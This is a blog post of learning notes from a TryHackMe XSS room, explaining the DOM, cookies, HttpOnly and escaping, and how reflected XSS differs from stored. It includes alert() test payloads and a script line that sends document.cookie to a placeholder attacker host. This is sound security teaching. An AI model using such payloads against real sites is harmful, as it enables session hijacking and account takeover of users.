---
no: 13
title: "Intro to XSS: Reflected and Stored"
summary: "What I needed to know before XSS made sense (the DOM, cookies, escaping), where payloads go, and how reflected differs from stored. Notes from TryHackMe."
series: XSS
part: 1
tags: [xss, tryhackme, reflected xss, stored xss, cookie]
---

I'd already stolen a cookie with stored XSS in [Cupid's Matchmaker](/posts/cupids-matchmaker/). This time I'm going back to the basics, with notes from TryHackMe's [XSS Introduction](https://tryhackme.com/room/xssintroduction) room.

## Things to know first

### The DOM

The DOM (Document Object Model) is the page as it exists in your browser's memory. The HTML loads once and becomes a tree of elements. After that, JavaScript changes the page by finding an element in the tree and updating it.

What made it click for me: **the DOM lives in the user's browser, not on the server.** `fetch` brings data over from the server, then JavaScript puts it into the tree.

### URL parameters

Everything after the question mark. Here, `q` has the value `hello`:

```
https://example.com/search?q=hello
```

### JavaScript

The language that runs inside the browser, and what most XSS payloads are written in. It can:

- read and modify the DOM
- send network requests
- access cookies

If I can get my own script onto a page, I can do all of that too. That's why XSS matters.

### Cookies and HttpOnly

Cookies hold small bits of data, like session IDs and preferences. If JavaScript can read the session cookie, an attacker can steal it and act as that user, maybe even the admin. That's session hijacking.

The `HttpOnly` flag stops JavaScript from reading a cookie. It doesn't stop XSS, though: the script still runs, it just can't see that cookie.

### Escaping

Turning special characters into a form the browser treats as text instead of code, such as `<` into `&lt;`:

```html
<!-- Not escaped: this runs -->
<script>alert(1)</script>

<!-- Escaped: this only shows up as text -->
&lt;script&gt;alert(1)&lt;/script&gt;
```

So escaping is the defender's job. An attacker looks for the spot where it's missing or done wrong.

## Where do payloads go?

Anywhere a site takes user input and displays it:

- search boxes
- comment sections
- profile names
- feedback forms
- URL parameters

The usual first test is `alert()`:

```html
<script>alert(1)</script>
```

If the box pops up, my code is running, and I can move on to other scripts.

## Reflected XSS

The site takes input from a query string, form field or header and prints it straight back in the response, unchecked:

```
https://example.com/search?q=<script>alert(1)</script>
```

Nothing gets saved, so the victim has to make that request themselves, usually by clicking a crafted link.

Sites clean input in different ways, so there's no single magic payload. It depends on the filter and on where the input lands in the page. Working around that is what people call filter bypassing.

### So how does the cookie get stolen?

The script runs in the victim's browser, as part of that site. It can read the victim's cookie and send it to the attacker's server. This is the payload I used in Cupid's Matchmaker:

```html
<script>fetch('http://ATTACKER_IP:8000/?c='+document.cookie)</script>
```

If the cookie is `HttpOnly`, this won't read it.

## Stored XSS

Here the payload is **saved** on the server, but it still **runs** in the victim's browser. Take a comment section:

1. I post a comment containing an XSS payload.
2. The site saves it as is.
3. It publishes the comment without escaping it, so it becomes a real script in the page's HTML.
4. The script runs for everyone who opens the page.

XSS is a bit like a germ: it doesn't matter how it got in, whoever opens it catches it.

## Side by side

| | Reflected | Stored |
|---|---|---|
| Where's the payload? | In the request | Saved on the server |
| Who's affected? | Whoever makes that request | Everyone who opens the page |
| Where does it run? | The victim's browser | The victim's browser |

> **Lesson learned**
> The root cause is always the same: the site prints user input as if it were code. When I see an input field, I should ask two things: where does my text get displayed, and who opens it?
